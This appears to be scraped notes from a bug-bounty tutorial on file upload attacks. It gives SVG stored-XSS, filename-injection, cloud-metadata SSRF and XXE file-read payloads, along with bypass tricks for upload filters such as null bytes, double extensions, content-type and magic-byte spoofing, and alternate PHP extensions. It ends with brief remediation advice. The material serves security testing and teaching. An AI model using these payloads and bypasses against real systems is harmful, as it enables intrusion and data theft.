# YesWeHack - File Upload Attacks (Part 2)
Source: https://www.yeswehack.com/learn-bug-bounty/file-upload-attacks-part-2
Scraped: 2026-11-29 (from search excerpt + methodology)

## Beyond RCE: impact via content, not just execution
### Stored XSS via SVG/HTML
If the app doesn't sanitize/validate image content and allows SVG, embed a script. SVG payload:
```
<?xml version="1.0" standalone="no"?>
<svg version="1.1" xmlns="http://www.w3.org/2000/svg">
  <script type="text/javascript">alert(document.domain);</script>
</svg>
```
Also inject XSS via the FILENAME: `filename=<script>alert(document.domain)</script>.png`. Works only if the SVG/HTML is served SAME-ORIGIN with `Content-Type: image/svg+xml` (then the script runs in the app origin).
### SSRF via SVG/HTML
`<iframe src="http://169.254.169.254/latest/meta-data/"></iframe>` in an uploaded HTML, or SVG `<image href>`.
### XXE via SVG (XML)
```
<?xml version="1.0" standalone="yes"?><!DOCTYPE test [ <!ENTITY xxe SYSTEM "file:///etc/hostname" > ]><svg ...><text>&xxe;</text></svg>
```
Upload -> open -> /etc/hostname displayed. If simple XXE blocked, try SSRF-via-XXE or OOB XXE. Office/SOAP/XML upload endpoints also = XXE (cross-ref xxe skill).

## File Upload bypasses
- **Null byte (%00):** `test.html%00` (blocked `test.html` allowed with null byte; truncates at null in C-level handlers / pathinfo()).
- **Nth extension:** `test.png.html`, `test.nothing.jpg.html` (multiple extensions).
- **Content-Type bypass:** change `content_type=application/php` to `image/png` while keeping `filename=test.php`.
- **Magic byte bypass:** prepend a legit file signature (e.g. `GIF89a`) to the payload content so signature validation passes.
- **Client-side validation bypass:** rename .php->.png to pass the client, intercept in Burp, rename back to .php + set content-type application/php, forward (no server-side check).
- **Blacklist extension bypass:** `test.php3`, `test.PhP`, `test.PHp` (case + alt extensions).
- **Homograph/punycode:** visually-similar unicode char for a blocked letter: `test.ｐhp` (fullwidth p).

## Tools
PortSwigger file-upload-traverser, Upload Scanner, Fuxploider (almandin).

## Tips
Enumerate ALL usable attack extensions + list allowed ones. Don't rush to report a low-impact SVG XSS - explore SSRF/XXE. Map the upload workflow for business-logic flaws. Files often stored on the app server (high RCE chance) though many orgs now use sandboxed cloud buckets.

## Remediation
Validate content + sanitize; strict extension allowlist; validate size; sanitize filename param; see OWASP Unrestricted File Upload.
